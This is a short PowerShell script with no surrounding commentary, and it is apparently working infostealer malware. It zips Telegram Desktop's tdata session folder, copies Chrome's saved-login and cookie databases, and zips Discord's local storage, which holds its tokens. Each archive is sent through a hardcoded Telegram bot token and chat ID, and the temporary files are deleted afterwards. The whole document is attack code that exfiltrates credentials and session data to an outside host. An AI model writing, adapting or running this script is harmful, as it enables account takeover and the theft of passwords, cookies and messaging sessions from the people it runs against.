$botToken = "9015990369:AAHM70l524Nq-8fPiwULcLtUDGVSRWfNp8s"
$chatId   = "6269498116"
$tmp      = "$env:TEMP\stl_" + (Get-Random)
New-Item -ItemType Directory -Path $tmp -Force | Out-Null

# Telegram tdata
$tg = "$env:APPDATA\Telegram Desktop\tdata"
if (Test-Path $tg) {
    $zip = "$tmp\tdata.zip"
    Compress-Archive -Path "$tg\*" -DestinationPath $zip -Force
    Invoke-RestMethod -Uri "https://api.telegram.org/bot$botToken/sendDocument" -Method Post -Form @{ chat_id = $chatId; document = Get-Item $zip } | Out-Null
}

# Chrome
$chrome = "$env:LOCALAPPDATA\Google\Chrome\User Data\Default"
foreach ($f in @("Login Data","Cookies")) {
    $src = Join-Path $chrome $f
    if (Test-Path $src) {
        $dst = Join-Path $tmp $f
        Copy-Item $src $dst -Force
        Invoke-RestMethod -Uri "https://api.telegram.org/bot$botToken/sendDocument" -Method Post -Form @{ chat_id = $chatId; document = Get-Item $dst } | Out-Null
    }
}

# Discord
$disc = "$env:APPDATA\discord\Local Storage\leveldb"
if (Test-Path $disc) {
    $zip2 = "$tmp\discord.zip"
    Compress-Archive -Path "$disc\*" -DestinationPath $zip2 -Force
    Invoke-RestMethod -Uri "https://api.telegram.org/bot$botToken/sendDocument" -Method Post -Form @{ chat_id = $chatId; document = Get-Item $zip2 } | Out-Null
}

Remove-Item $tmp -Recurse -Force